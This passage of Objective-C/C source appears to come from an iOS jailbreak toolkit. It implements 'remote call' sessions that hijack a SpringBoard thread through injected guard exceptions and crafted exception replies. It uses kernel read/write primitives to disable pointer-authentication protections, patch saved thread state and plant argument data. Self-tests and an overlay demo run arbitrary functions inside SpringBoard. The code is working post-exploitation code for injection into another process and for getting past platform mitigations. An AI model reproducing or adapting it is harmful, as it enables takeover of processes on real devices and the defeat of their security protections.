                             uint64_t task)
{
    memset(s, 0, sizeof(*s));
    s->thread = thread;
    s->tro = tro;
    s->task = task;
    // Platform tasks (SpringBoard) enforce PAC on exception-reply state.
    // Disable user JOP on the target thread first: this is safe to attempt
    // before any exception is armed, and on failure we abort with the target
    // untouched instead of delivering a guard we cannot answer.
    if (!rc_target_disable_user_jop(thread)) {
        NSLog(@"[rc] session: target JOP disable failed; aborting before guard");
        return NO;
    }
    s->exPort = rc_create_exception_port();
    if (!s->exPort) return NO;
    if (!rc_install_actions(thread, tro, s->exPort)) return NO;

    uint64_t troTask = rc64_safe(tro + RC_TRO_TASK);
    uint64_t arr = rc64_safe(tro + RC_TRO_EXC_ACTIONS);
    NSLog(@"[rc] session: task=%#llx tro_task@0x28=%#llx actions=%#llx", task,
          troTask, arr);
    if (rc_kptr_ok(arr)) {
        for (int ty = 0; ty < 2; ty++) {
            int t = ty == 0 ? RC_EXC_BAD_ACCESS_TYPE : RC_EXC_GUARD_TYPE;
            uint64_t ea = arr + RC_EA_STRIDE * t;
            uint64_t portRaw = rc64_safe(ea + RC_EA_PORT);
            NSLog(@"[rc] session: action[%d] port=%#llx flavor=%u behavior=%#x "
                  "priv=%u hard=%u", t, rc_unpac_ptr(portRaw),
                  rc32_safe(ea + RC_EA_FLAVOR), rc32_safe(ea + RC_EA_BEHAVIOR),
                  rc32_safe(ea + 0x10), rc32_safe(ea + 0x14));
        }
    }
    if (!task) return NO;
    if (!rc_inject_guard(thread, task)) return NO;

    rc_exception_message exc;
    // The AST fires on the thread's next return to userspace.
    if (!rc_wait_exception(s->exPort, &exc, 10000)) return NO;
    if (exc.exception != RC_EXC_GUARD_TYPE) {
        NSLog(@"[rc] session: unexpected exception %u", exc.exception);
        rc_reply(&exc, &exc.threadState);
        return NO;
    }
    s->original = exc.threadState;
    s->haveOriginal = YES;
    // Hold this guard: the thread stays blocked in exception_deliver until
    // the first call answers it directly.  This is the same wait as a park,
    // without the extra fault/reply pair (and its exact-zero clear).
    s->pending = exc;
    s->havePending = YES;
    NSLog(@"[rc] session: ready (guard held), original pc=%#llx sp=%#llx",
          s->original.__pc, s->original.__sp);
    return YES;
}

// Re-arm the session after a stop(): the exception action installed by
// rc_session_start still points at s->exPort, so only the guard is injected
// again.  This lets a watchdog-monitored main thread return to its run loop
// and check in between batches of remote calls; without it, watchdogd kills
// SpringBoard after 60 seconds without a checkin.
static BOOL rc_session_resume(rc_session *s)
{
    if (!s->exPort || !s->thread || !s->task || s->havePending) return NO;
    if (!rc_inject_guard(s->thread, s->task)) return NO;
    rc_exception_message exc;
    if (!rc_wait_exception(s->exPort, &exc, 10000)) return NO;
    if (exc.exception != RC_EXC_GUARD_TYPE) {
        NSLog(@"[rc] session: resume unexpected exception %u", exc.exception);
        rc_reply(&exc, &exc.threadState);
        return NO;
    }
    s->original = exc.threadState;
    s->haveOriginal = YES;
    s->pending = exc;
    s->havePending = YES;
    NSLog(@"[rc] session: resumed (guard held), original pc=%#llx sp=%#llx",
          s->original.__pc, s->original.__sp);
    return YES;
}

// One remote call.  Consumes the parked fault, runs fn with up to 8 args,
// captures the return value and re-parks the thread.
// Core remote call.  data19, when given, overwrites x19..x28 in the reply
// state; setjmp(env) stores exactly those registers at env+0x00..0x47 (the
// x19..x28 slots are stored raw), which is how short argument data (UTF-8
// keys, image names) is planted in the target without any memory-write
// primitive.
static uint64_t rc_session_call_core(rc_session *s, uint64_t fn,
                                     const uint64_t *args, int nargs,
                                     const uint64_t *data19, int ndata,
                                     int timeoutMs)
{
    if (!s->havePending) {
        if (!rc_wait_exception(s->exPort, &s->pending, timeoutMs)) return 0;
        s->havePending = YES;
    }
    rc_exception_message exc = s->pending;
    s->havePending = NO;
    rc_thread_state64 st = exc.threadState;
    for (int i = 0; i < nargs && i < 8; i++) st.__x[i] = args[i];
    for (int i = 0; i < ndata && i < 10; i++) st.__x[19 + i] = data19[i];
    st.__pc = fn;
    st.__lr = RC_FAKE_LR;
    if (!rc_target_clear_in_mach_exception(s->thread)) {
        NSLog(@"[rc] call: cannot clear TH_IN_MACH_EXCEPTION; aborting call");
        return 0;
    }
    rc_reply(&exc, &st);

    rc_exception_message exc2;
    if (!rc_wait_exception(s->exPort, &exc2, timeoutMs)) return 0;
    s->pending = exc2;
    s->havePending = YES;
    uint64_t ret = exc2.threadState.__x[0];
    BOOL clean = ((exc2.threadState.__pc & 0xFFFFFFFFFFULL) == RC_FAKE_LR);
    NSLog(@"[rc] call: fn=%#llx ret=%#llx pc=%#llx%s", fn, ret,
          exc2.threadState.__pc, clean ? "" : " (unexpected fault)");
    return ret;
}

static uint64_t rc_session_call(rc_session *s, uint64_t fn, const uint64_t *args,
                                int nargs, int timeoutMs)
{
    return rc_session_call_core(s, fn, args, nargs, NULL, 0, timeoutMs);
}

static uint64_t rc_session_call_data(rc_session *s, uint64_t fn,
                                     const uint64_t *args, int nargs,
                                     const uint64_t *data19, int ndata,
                                     int timeoutMs)
{
    return rc_session_call_core(s, fn, args, nargs, data19, ndata, timeoutMs);
}

// Restore the thread's original state (consumes the pending parked fault).
// The state is passed back verbatim, flags included: the delivered flags
// carry the kernel-signing/user-diversifier bits that make the real PC/LR
// (in particular a possible IB-signed LR) round-trip correctly.
static void rc_session_stop(rc_session *s, int timeoutMs)
{
    if (!s->havePending) {
        if (!rc_wait_exception(s->exPort, &s->pending, timeoutMs)) return;
        s->havePending = YES;
    }
    if (!rc_target_clear_in_mach_exception(s->thread)) {
        NSLog(@"[rc] session: cannot clear TH_IN_MACH_EXCEPTION; not restoring");
        return;
    }
    rc_reply_with_state(&s->pending, &s->original);
    s->havePending = NO;
    NSLog(@"[rc] session: restored pc=%#llx flags=%#x", s->original.__pc,
          s->original.__flags);
}

// --- Stage A: self test on a thread of our own task ------------------------

static volatile int g_rcSpin = 0;

static void *rc_spin_thread(void *arg)
{
    (void)arg;
    while (!g_rcSpin) {
        // Enter and leave the kernel every iteration: the thread's ASTs are
        // processed on the return-to-user path, which is what delivers the
        // guard exception.  A pure userspace spin never runs ast_taken.
        getpid();
        __asm__ __volatile__("yield" ::: "memory");
    }
    return NULL;
}

// Find a thread that appeared in the task's thread list after `before` was
// snapshotted.  Independent of IPC table decoding.
static uint64_t rc_list_new_thread(const uint64_t *before, int nb, uint64_t task,
                                   uint64_t exclude)
{
    uint64_t after[64];
    int na = rc_task_thread_list(task, after, 64);
    for (int i = 0; i < na; i++) {
        if (!after[i] || after[i] == exclude) continue;
        BOOL seen = NO;
        for (int j = 0; j < nb; j++) {
            if (before[j] == after[i]) { seen = YES; break; }
        }
        if (!seen && rc_tro_of(after[i])) return after[i];
    }
    return 0;
}

int frankiesl0p_rc_insttest(void)
{
    NSLog(@"[rc] insttest start");
    jbinfo_initialize_boot_constants();
    libjailbreak_translation_init();
    g_rcSpin = 0;

    uint64_t task = task_self();
    uint64_t selfIpc = rc_thread_by_port(mach_thread_self());
    uint64_t space = task ? kread_ptr(task + koffsetof(task, itk_space)) : 0;
    NSLog(@"[rc] insttest: task=%#llx selfIpc=%#llx space=%#llx", task, selfIpc,
          space);

    rc_guard_control();

    uint64_t before[64];
    int nb = rc_task_thread_list(task, before, 64);
    pthread_t pt = NULL;
    if (pthread_create(&pt, NULL, rc_spin_thread, NULL) != 0) {
        NSLog(@"[rc] insttest: pthread_create failed");
        return -1;
    }
    pthread_detach(pt);
    mach_port_t thrPort = pthread_mach_thread_np(pt);
    usleep(100000);

    uint64_t ipcKobj = task_get_ipc_port_kobject(task, thrPort);
    uint64_t ipcTro = ipcKobj ? kread64(ipcKobj + RC_THREAD_T_TRO) : 0;
    uint64_t byList = rc_list_new_thread(before, nb, task, 0);
    uint64_t thr = rc_tro_of(ipcKobj) ? ipcKobj : (rc_tro_of(byList) ? byList : 0);
    uint64_t tro = rc_tro_of(thr);
    if (!thr && space) {
        uint64_t tblRaw = kread64(space + 0x48);
        uint64_t tbl = kread_smrptr(space + 0x48);
        uint64_t entry = tbl + 0x18 * (thrPort >> 8);
        NSLog(@"[rc] insttest: ipc diag tblRaw=%#llx tbl=%#llx entry=%#llx "
              "obj=%#llx", tblRaw, tbl, entry, kread_ptr(entry));
    }
    NSLog(@"[rc] insttest: thread=%#llx tro=%#llx port=%#x ipcKobj=%#llx "
          "ipcTro=%#llx byList=%#llx", thr, tro, thrPort, ipcKobj, ipcTro,
          byList);
    if (!thr || !tro) return -1;

    rc_session s;
    if (!rc_session_start(&s, thr, tro, task_self())) {
        NSLog(@"[rc] insttest: session start failed");
        g_rcSpin = 1;
        return -1;
    }

    uint64_t getpidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    uint64_t args[8] = {0};
    uint64_t pid = rc_session_call(&s, getpidFn, args, 0, 5000);
    BOOL ok = (pid == (uint64_t)getpid());
    NSLog(@"[rc] insttest: getpid=%#llx expect=%#llx -> %s", pid,
          (uint64_t)getpid(), ok ? "PASS" : "FAIL");

    rc_session_stop(&s, 5000);
    g_rcSpin = 1;
    mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    NSLog(@"[rc] insttest done ok=%d", ok);
    return ok ? 0 : -1;
}

// --- Stage B: SpringBoard target ------------------------------------------

int frankiesl0p_rc_sbtest(void)
{
    NSLog(@"[rc] sbtest start");
    jbinfo_initialize_boot_constants();
    libjailbreak_translation_init();

    uint64_t proc = rc_proc_by_name("SpringBoard");
    if (!proc) {
        NSLog(@"[rc] sbtest: SpringBoard not found");
        return -1;
    }
    uint64_t task = proc_task(proc);
    uint32_t pid = rc32_safe(proc + (koffsetof(proc, pid) ? koffsetof(proc, pid) : 0x60));
    uint64_t threads[16];
    int n = rc_task_threads2(task, threads, 16);
    NSLog(@"[rc] sbtest: proc=%#llx task=%#llx pid=%u threads=%d", proc, task,
          pid, n);
    for (int i = 0; i < n; i++) {
        uint64_t tro = rc_tro_of(threads[i]);
        NSLog(@"[rc] sbtest: thread[%d]=%#llx tro=%#llx", i, threads[i], tro);
    }
    if (n < 1) return -1;

    uint64_t target = threads[0];
    uint64_t tro = rc_tro_of(target);
    if (!tro) return -1;

    rc_session s;
    if (!rc_session_start(&s, target, tro, task)) {
        NSLog(@"[rc] sbtest: session start failed");
        return -1;
    }

    uint64_t getpidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    uint64_t args[8] = {0};
    uint64_t rpid = rc_session_call(&s, getpidFn, args, 0, 5000);
    BOOL ok = (rpid == (uint64_t)pid);
    NSLog(@"[rc] sbtest: getpid=%#llx expect=%u -> %s", rpid, pid,
          ok ? "PASS" : "FAIL");

    rc_session_stop(&s, 5000);
    mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    NSLog(@"[rc] sbtest done ok=%d", ok);
    return ok ? 0 : -1;
}

// Test whether the kernel accepts raw (unsigned) user PC/LR in an exception
// reply and signs them itself, which would remove the need for the oracle.
int frankiesl0p_rc_signargtest(void)
{
    NSLog(@"[rc] signargtest start");
    mach_port_t exPort = rc_create_exception_port();
    if (!exPort) return -1;
    mach_port_t thr = MACH_PORT_NULL;
    if (thread_create(mach_task_self(), &thr) != KERN_SUCCESS) return -1;
    thread_set_exception_ports(thr,
        EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION | EXC_MASK_GUARD, exPort,
        EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
    void *stack = malloc(0x8000);
    memset(stack, 0, 0x8000);
    void *getpidPtr = dlsym(RTLD_DEFAULT, "getpid");

    rc_thread_state64 st;
    memset(&st, 0, sizeof(st));
    st.__sp = (uint64_t)(uintptr_t)stack + 0x7000;
    st.__pc = 0x401;
    st.__lr = 0x401;
    kern_return_t kr = thread_set_state(thr, ARM_THREAD_STATE64,
        (thread_state_t)&st, ARM_THREAD_STATE64_COUNT);
    if (kr == KERN_SUCCESS) kr = thread_resume(thr);
    NSLog(@"[rc] signargtest bootstrap kr=%#x", kr);

    rc_exception_message exc;
    memset(&exc, 0, sizeof(exc));
    kr = mach_msg(&exc.Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                  RC_EXCEPTION_MSG_SIZE, exPort, 3000, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] first exception failed kr=%#x", kr);
        thread_terminate(thr);
        mach_port_destruct(mach_task_self(), exPort, 0, 0);
        return -1;
    }
    NSLog(@"[rc] exc1 pc=%#llx lr=%#llx sp=%#llx flags=%#x", exc.threadState.__pc,
          exc.threadState.__lr, exc.threadState.__sp, exc.threadState.__flags);

    rc_thread_state64 st2 = exc.threadState;
    st2.__pc = (uint64_t)(uintptr_t)getpidPtr;   // raw, unsigned
    st2.__lr = 0x401;                             // raw, unsigned
    st2.__flags = 0;
    rc_reply_with_state(&exc, &st2);

    rc_exception_message exc2;
    memset(&exc2, 0, sizeof(exc2));
    kr = mach_msg(&exc2.Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                  RC_EXCEPTION_MSG_SIZE, exPort, 5000, MACH_PORT_NULL);
    int ok = 0;
    if (kr == KERN_SUCCESS) {
        NSLog(@"[rc] exc2 pc=%#llx lr=%#llx x0=%#llx flags=%#x", 
              exc2.threadState.__pc, exc2.threadState.__lr,
              exc2.threadState.__x[0], exc2.threadState.__flags);
        ok = (exc2.threadState.__x[0] == (uint64_t)getpid());
        rc_reply_with_state(&exc2, &exc2.threadState);
    } else {
        NSLog(@"[rc] second exception failed kr=%#x (%s)", kr,
              mach_error_string(kr));
    }
    thread_terminate(thr);
    mach_port_destruct(mach_task_self(), exPort, 0, 0);
    free(stack);
    NSLog(@"[rc] signargtest done ok=%d", ok);
    return ok ? 0 : -1;
}

// Raw saved-state call test: patch a blocked thread's saved PC to getpid and
// its LR to the unsigned 0x401.  getpid runs, its ret aborts (unsigned LR) and
// the exception carries x0 = return value.  If this works, remote calls need
// no signed exception replies.
int frankiesl0p_rc_rawcalltest(void)
{
    NSLog(@"[rc] rawcalltest start");
    mach_port_t rcvPort = MACH_PORT_NULL;
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &rcvPort);
    mach_port_insert_right(mach_task_self(), rcvPort, rcvPort,
                           MACH_MSG_TYPE_MAKE_SEND);
    mach_port_t exPort = rc_create_exception_port();
    uint64_t task = proc_self() + ksizeof(proc);
    uint64_t base = 0;
    mach_port_t thr = rc_new_thread(task, &base);
    if (!thr || !base) return -1;
    thread_set_exception_ports(thr, EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION |
        EXC_MASK_GUARD | EXC_MASK_BREAKPOINT | EXC_MASK_ARITHMETIC, exPort,
        EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
    void *stack = malloc(0x8000);
    void *msgBuf = calloc(1, 0x1000);
    memset(stack, 0, 0x8000);
    void *machMsgTrap = dlsym(RTLD_DEFAULT, "mach_msg_trap");
    void *getpidPtr = dlsym(RTLD_DEFAULT, "getpid");

    rc_thread_state64 st;
    memset(&st, 0, sizeof(st));
    st.__sp = (uint64_t)(uintptr_t)stack + 0x7000;
    st.__pc = (uint64_t)(uintptr_t)machMsgTrap;
    st.__lr = 0x401;
    st.__x[0] = (uint64_t)(uintptr_t)msgBuf;
    st.__x[1] = 2;
    st.__x[3] = 0x100;
    st.__x[4] = rcvPort;
    kern_return_t kr = thread_set_state(thr, ARM_THREAD_STATE64,
        (thread_state_t)&st, ARM_THREAD_STATE64_COUNT);
    if (kr == KERN_SUCCESS) kr = thread_resume(thr);
    usleep(200000);

    uint64_t statePtr = rc_saved_state_ptr(base);
    uint64_t origPc = statePtr ? kread64(statePtr + RC_STATE_PC) : 0;
    NSLog(@"[rc] rawcall state=%#llx origPc=%#llx createKr=%#x", statePtr,
          origPc, kr);
    int ok = 0;
    if (statePtr && (origPc >> 40) == 0) {
        uint64_t pc = (uint64_t)(uintptr_t)getpidPtr;
        uint64_t lr = 0x401;
        krw_kwritebuf(statePtr + RC_STATE_PC, &pc, 8);
        krw_kwritebuf(statePtr + RC_STATE_LR, &lr, 8);
        uint8_t sendBuf[0x18] = {0};
        mach_msg_header_t *hdr = (mach_msg_header_t *)sendBuf;
        hdr->msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
        hdr->msgh_size = 0x18;
        hdr->msgh_remote_port = rcvPort;
        mach_msg(hdr, MACH_SEND_MSG, 0x18, 0, MACH_PORT_NULL,
                 MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);

        rc_exception_message exc;
        memset(&exc, 0, sizeof(exc));
        kr = mach_msg(&exc.Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                      RC_EXCEPTION_MSG_SIZE, exPort, 5000, MACH_PORT_NULL);
        if (kr == KERN_SUCCESS) {
            NSLog(@"[rc] rawcall exc=%#x code=%#llx,%#llx pc=%#llx lr=%#llx "
                  "x0=%#llx want=%#llx", exc.exception, exc.codeFirst,
                  exc.codeSecond, exc.threadState.__pc, exc.threadState.__lr,
                  exc.threadState.__x[0], (uint64_t)getpid());
            ok = (exc.threadState.__x[0] == (uint64_t)getpid());
            rc_reply_with_state(&exc, &exc.threadState);
        } else {
            NSLog(@"[rc] rawcall no exception kr=%#x (%s)", kr,
                  mach_error_string(kr));
        }
    }
    thread_terminate(thr);
    mach_port_destruct(mach_task_self(), exPort, 0, 0);
    mach_port_destruct(mach_task_self(), rcvPort, 0, 0);
    free(stack);
    free(msgBuf);
    NSLog(@"[rc] rawcalltest done ok=%d", ok);
    return ok ? 0 : -1;
}

// --- remote memory + SpringBoard UI demo -----------------------------------

// Page-table root (tte) of a foreign process, for vreadbuf/vwritebuf.
// task->map and vm_map->pmap are PAC-signed pointers: decode with the 40-bit
// canonical form first (the bit-55 heuristic in kread_ptr is not reliable),
// then fall back to kread_ptr.  pmap->ttep is a physical address and must be
// passed through unchanged (its low [13:10] bits select the SURT slot).
static uint64_t rc_unpac_kptr(uint64_t raw)
{
    if (!raw) return 0;
    return (raw & 0xFFFFFFFFFFULL) | 0xFFFFFF0000000000ULL;
}

static uint64_t rc_ttep_for_proc(uint64_t proc)
{
    uint64_t task = proc_task(proc);
    if (!rc_kptr_ok(task)) return 0;
    uint64_t rawMap = kread64(task + koffsetof(task, map));
    uint64_t map = rc_unpac_kptr(rawMap);
    if (!rc_kptr_ok(map)) map = kread_ptr(task + koffsetof(task, map));
    if (!rc_kptr_ok(map)) return 0;
    uint64_t rawPmap = kread64(map + koffsetof(vm_map, pmap));
    uint64_t pmap = rc_unpac_kptr(rawPmap);
    if (!rc_kptr_ok(pmap)) pmap = kread_ptr(map + koffsetof(vm_map, pmap));
    if (!rc_kptr_ok(pmap)) return 0;
    uint64_t ttep = kread64(pmap + koffsetof(pmap, ttep));
    NSLog(@"[rc] ttep: task=%#llx rawMap=%#llx map=%#llx rawPmap=%#llx "
          "pmap=%#llx ttep=%#llx", task, rawMap, map, rawPmap, pmap, ttep);
    return ttep;
}

static uint64_t g_rcMsgSend;
#define RC_CLASS_CACHE 16
static uint64_t g_rcClassCache[RC_CLASS_CACHE];
static const char *g_rcClassNames[RC_CLASS_CACHE];
static int g_rcClassCount;

static uint64_t rc_nsclass(const char *name)
{
    extern Class objc_getClass(const char *);
    static int loaded;
    if (!loaded) {
        dlopen("/System/Library/Frameworks/Foundation.framework/Foundation",
               RTLD_NOW);
        dlopen("/System/Library/Frameworks/UIKit.framework/UIKit", RTLD_NOW);
        dlopen("/System/Library/Frameworks/QuartzCore.framework/QuartzCore",
               RTLD_NOW);
        loaded = 1;
    }
    for (int i = 0; i < g_rcClassCount; i++) {
        if (!strcmp(g_rcClassNames[i], name)) return g_rcClassCache[i];
    }
    uint64_t c = (uint64_t)(uintptr_t)objc_getClass(name);
    NSLog(@"[rc] class %s = %#llx", name, c);
    if (c && g_rcClassCount < RC_CLASS_CACHE) {
        g_rcClassCache[g_rcClassCount] = c;
        g_rcClassNames[g_rcClassCount] = name;
        g_rcClassCount++;
    }
    return c;
}

static uint64_t rc_sell(const char *name)
{
    extern SEL sel_registerName(const char *);
    return (uint64_t)(uintptr_t)sel_registerName(name);
}

// objc_msgSend(receiver, selector, arg1..arg4) in the target process.
static uint64_t rc_msg(rc_session *s, uint64_t recv, const char *sel,
                       int nargs, uint64_t a1, uint64_t a2, uint64_t a3,
                       uint64_t a4)
{
    uint64_t args[8] = { recv, rc_sell(sel), a1, a2, a3, a4, 0, 0 };
    uint64_t r = rc_session_call(s, g_rcMsgSend, args, 2 + nargs, 8000);
    NSLog(@"[rc] msg %s -> %#llx (nargs=%d)", sel, r, nargs);
    return r;
}

// --- SpringBoard overlay demo ----------------------------------------------
//
// Argument data is planted with setjmp(): the exception reply controls
// x19..x28, and setjmp stores exactly those registers raw at env+0x00..0x47,
// so each setjmp call writes 80 controlled bytes into the target.  Double
// arguments (CGFloat / CFTimeInterval) are produced by difftime(), whose
// return value stays in d0 across the exception round trip.

#define RC_SPILL_BYTES   80
#define RC_SPILL_STRIDE  0x50
#define RC_TABLE_MAX     0x140
#define RC_PHASE_PAUSE_US (12 * 1000 * 1000ULL)

// kern.bootsessionuuid is withheld from third-party apps on this build, so the
// cache boot key uses the exact kern.boottime tuple instead.
static NSString *rc_boot_uuid(void)
{
    static NSString *uuid;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        struct timeval bt = {0};
        size_t size = sizeof(bt);
        if (sysctlbyname("kern.boottime", &bt, &size, NULL, 0) == 0 &&
            bt.tv_sec > 0) {
            uuid = [NSString stringWithFormat:@"bt-%lld-%06d",
                (long long)bt.tv_sec, (int)bt.tv_usec];
        }
        if (!uuid.length) uuid = @"";
    });
    return uuid;
}

static NSString *rc_sb_cache_path(void)
{
    return [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/sb_proc.plist"];
}

// SpringBoard's pid from the live kern.proc.all list.  -1 when unavailable
// (sandbox) so the caller falls back to a list walk instead of trusting a
// cached kernel pointer.
static int32_t rc_live_pid_by_name(const char *name)
{
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0 };
    size_t len = 0;
    if (sysctl(mib, 4, NULL, &len, NULL, 0) != 0 || len == 0 ||
        len > 4 * 1024 * 1024) {
        return -1;
    }
    void *buf = malloc(len);
    if (!buf) return -1;
    if (sysctl(mib, 4, buf, &len, NULL, 0) != 0) {
        free(buf);
        return -1;
    }
    int32_t found = -1;
    size_t count = len / sizeof(struct kinfo_proc);
    struct kinfo_proc *kp = (struct kinfo_proc *)buf;
    for (size_t i = 0; i < count; i++) {
        if (strncmp(kp[i].kp_proc.p_comm, name, 16) == 0) {
            found = kp[i].kp_proc.p_pid;
            break;
        }
    }
    free(buf);
    return found;
}

// A cached proc/task/thread tree is only safe to touch while it belongs to the
// live SpringBoard.  After a respawn (respring) the old proc structs are freed;
// the slab can be reclaimed and unmapped, and a bulk read aimed at one of those
// addresses panics the kernel in host_statistics64 (observed 23:18,
// far 0xffffffe4e00cc790).  The p_comm check cannot see this because freed
// memory often still spells the old name, so require a live pid identity match
// and perform NO kernel read on the cache path.
static uint64_t rc_cached_sb_proc(void)
{
    NSDictionary *cache =
        [NSDictionary dictionaryWithContentsOfFile:rc_sb_cache_path()];
    if (![cache[@"boot"] isEqualToString:rc_boot_uuid()]) return 0;
    uint64_t proc = [cache[@"proc"] unsignedLongLongValue];
    int32_t cachedPid = [cache[@"pid"] intValue];
    if (!rc_kptr_ok(proc) || cachedPid <= 0) return 0;
    int32_t livePid = rc_live_pid_by_name("SpringBoard");
    if (livePid <= 0 || livePid != cachedPid) return 0;
    return proc;
}

static void rc_store_sb_proc(uint64_t proc, int32_t pid)
{
    if (!rc_kptr_ok(proc) || pid <= 0) return;
    NSDictionary *cache = @{ @"boot": rc_boot_uuid(), @"proc": @(proc),
                             @"pid": @(pid) };
    [cache writeToFile:rc_sb_cache_path() atomically:YES];
}

int rc_run(BOOL showOverlay, void (^progress)(NSInteger stage))
{
    int ok = 0;
    NSLog(@"[rc] demo start");
    jbinfo_initialize_boot_constants();
    if (progress) progress(0);

    uint64_t proc = rc_cached_sb_proc();
    BOOL fromCache = proc != 0;
    if (proc) {
        NSLog(@"[rc] demo: SpringBoard proc from cache=%#llx", proc);
    } else {
        proc = rc_proc_by_name("SpringBoard");
    }
    if (!proc) {
        NSLog(@"[rc] demo: SpringBoard not found");
        return -1;
    }
    // A cached proc can outlive the SpringBoard it pointed at (respring in the
    // same boot leaves a freed struct with the old name).  The cache path is
    // pid-validated; this is the second guard for a mid-boot respawn race: if
    // the address no longer yields a valid thread/tro, drop the cache and walk.
    uint64_t task = 0, thread = 0, tro = 0;
    uint32_t pid = 0;
    int n = 0;
    for (int attempt = 0; attempt < 2; attempt++) {
        task = proc_task(proc);
        pid = rc32_safe(proc +
            (koffsetof(proc, pid) ? koffsetof(proc, pid) : 0x60));
        uint64_t threads[16];
        n = rc_task_threads2(task, threads, 16);
        thread = n > 0 ? threads[0] : 0;
        tro = thread ? rc_tro_of(thread) : 0;
        NSLog(@"[rc] demo: proc=%#llx task=%#llx pid=%u threads=%d tro=%#llx",
              proc, task, pid, n, tro);
        if (n >= 1 && tro) {
            rc_store_sb_proc(proc, (int32_t)pid);
            break;
        }
        if (!fromCache) break;
        NSLog(@"[rc] demo: cached SpringBoard proc is stale; walking allproc");
        [[NSFileManager defaultManager] removeItemAtPath:rc_sb_cache_path()
                                                   error:NULL];
        fromCache = NO;
        proc = rc_proc_by_name("SpringBoard");
        if (!proc) {
            NSLog(@"[rc] demo: SpringBoard not found after cache drop");
            return -1;
        }
    }
    if (n < 1 || !tro) return -1;

    g_rcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "difftime");
    uint64_t atofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "atof");
    uint64_t getpidFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "getpid");
    NSLog(@"[rc] demo: setjmp=%#llx difftime=%#llx atof=%#llx", setjmpFn,
          difftimeFn, atofFn);
    if (!getpidFn || (showOverlay &&
        (!g_rcMsgSend || !mallocFn || !memsetFn || !setjmpFn || !difftimeFn ||
         !atofFn))) {
        return -1;
    }

    // Shared-cache constants/classes.  The linear timing function name is a
    // CFString object in the shared cache, valid in the target too.
    void *linearSym = dlsym(RTLD_DEFAULT, "kCAMediaTimingFunctionLinear");
    uint64_t linearName = linearSym ? *(uint64_t *)linearSym : 0;

    uint64_t appCls = 0, winCls = 0, imgCls = 0, ivCls = 0;
    uint64_t cfgCls = 0, strCls = 0, numCls = 0, animCls = 0, timingCls = 0;
    if (showOverlay) {
        appCls = rc_nsclass("UIApplication");
        winCls = rc_nsclass("UIWindow");
        imgCls = rc_nsclass("UIImage");
        ivCls = rc_nsclass("UIImageView");
        cfgCls = rc_nsclass("UIImageSymbolConfiguration");
        strCls = rc_nsclass("NSString");
        numCls = rc_nsclass("NSNumber");
        animCls = rc_nsclass("CABasicAnimation");
        timingCls = rc_nsclass("CAMediaTimingFunction");
    }
    if (showOverlay &&
        (!appCls || !winCls || !imgCls || !ivCls || !strCls || !numCls ||
         !animCls)) {
        NSLog(@"[rc] demo: class resolution failed");
        return -1;
    }

    // String table: the @2x logo's absolute path plus animation keys.
    NSString *imgPath = showOverlay ?
        [[NSBundle mainBundle] pathForResource:@"revealer_squircle"
                                        ofType:@"png"] : nil;
    if (showOverlay && !imgPath.length) {
        NSLog(@"[rc] demo: revealer_squircle.png missing from the app bundle");
        return -1;
    }
    char table[RC_TABLE_MAX] = {0};
    size_t len = 0;
    size_t offKeyX = 0, offKeyY = 0, offKeyBX = 0, offKeyBY = 0;
    size_t offDurX = 0, offDurY = 0, offStar = 0;
    int spills = 0;
    if (showOverlay) {
        const char *path = imgPath.fileSystemRepresentation;
        size_t pathLen = strlen(path) + 1;
        if (pathLen >= RC_TABLE_MAX) return -1;
        memcpy(table, path, pathLen);
        len = pathLen;
        offKeyX = len;
        strcpy(table + len, "position.x"); len += sizeof("position.x");
        offKeyY = len;
        strcpy(table + len, "position.y"); len += sizeof("position.y");
        offKeyBX = len;
        strcpy(table + len, "x"); len += sizeof("x");
        offKeyBY = len;
        strcpy(table + len, "y"); len += sizeof("y");
        offDurX = len;
        strcpy(table + len, "4.0"); len += sizeof("4.0");
        offDurY = len;
        strcpy(table + len, "10.1"); len += sizeof("10.1");
        offStar = len;
        strcpy(table + len, "star.fill"); len += sizeof("star.fill");
        if (len > RC_TABLE_MAX) return -1;
        spills = (int)((len + RC_SPILL_BYTES - 1) / RC_SPILL_BYTES);
        NSLog(@"[rc] demo: table=%zu bytes spills=%d path=%s",
              len, spills, path);
    }

    rc_session s;
    if (!rc_session_start(&s, thread, tro, task)) {
        NSLog(@"[rc] demo: session start failed");
        return -1;
    }
    if (progress) progress(1);
    if (!showOverlay) {
        if (progress) progress(2);
        uint64_t remotePID = rc_session_call(&s, getpidFn, NULL, 0, 8000);
        if (remotePID != pid) {
            NSLog(@"[rc] getpid preflight failed got=%llu expected=%u",
                  (unsigned long long)remotePID, pid);
            goto out;
        }
        if (progress) progress(3);
        ok = 1;
        goto out;
    }

    // ---- phase 1: scratch buffer, planted strings, overlay window ----
